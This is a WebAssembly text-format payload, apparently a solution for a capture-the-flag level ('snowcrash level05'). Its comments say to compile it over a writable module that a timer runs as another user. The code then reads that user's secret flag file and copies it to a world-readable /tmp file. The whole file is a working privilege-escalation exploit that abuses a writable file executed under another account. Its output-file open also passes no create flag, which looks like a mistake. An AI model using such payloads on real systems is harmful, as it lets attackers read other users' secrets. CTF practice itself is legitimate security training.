;; level05 payload — compile OVER the writable module with:
;;   wat2wasm payload.wat -o /opt/snowcrash/level05/metaverse.wasm
;; The metaverse timer runs `wasmtime --dir=/ metaverse.wasm` as flag05, so this
;; module reads /home/flag05/.flag and writes it to a world-readable /tmp file.
;; fd 3 is the preopened dir "/" (--dir=/), so paths are relative to root.
(module
  (import "wasi_snapshot_preview1" "path_open" (func $path_open (param i32 i32 i32 i32 i32 i64 i64 i32 i32) (result i32)))
  (import "wasi_snapshot_preview1" "fd_read"  (func $fd_read  (param i32 i32 i32 i32) (result i32)))
  (import "wasi_snapshot_preview1" "fd_write" (func $fd_write (param i32 i32 i32 i32) (result i32)))
  (memory (export "memory") 1)
  (data (i32.const 0)  "home/flag05/.flag")     ;; path relative to preopened dir (fd 3 = "/")
  (data (i32.const 32) "tmp/flag05.txt")
  (func $_start (export "_start")
    ;; open the flag for reading (fs_rights_base = FD_READ = 2)
    (drop (call $path_open (i32.const 3) (i32.const 0) (i32.const 0)  (i32.const 17) (i32.const 0) (i64.const 2)  (i64.const 2)  (i32.const 0) (i32.const 64)))
    (i32.store (i32.const 80) (i32.const 256))  ;; iovec.ptr for read buffer
    (i32.store (i32.const 84) (i32.const 1024)) ;; iovec.len
    (drop (call $fd_read  (i32.load (i32.const 64)) (i32.const 80) (i32.const 1) (i32.const 72)))
    ;; open the output for writing (fs_rights_base = FD_WRITE = 64)
    (drop (call $path_open (i32.const 3) (i32.const 0) (i32.const 32) (i32.const 14) (i32.const 0) (i64.const 64) (i64.const 64) (i32.const 0) (i32.const 68)))
    (i32.store (i32.const 88) (i32.const 256))  ;; write from same buffer
    (i32.store (i32.const 92) (i32.load (i32.const 72)))  ;; length actually read
    (drop (call $fd_write (i32.load (i32.const 68)) (i32.const 88) (i32.const 1) (i32.const 76))))
)
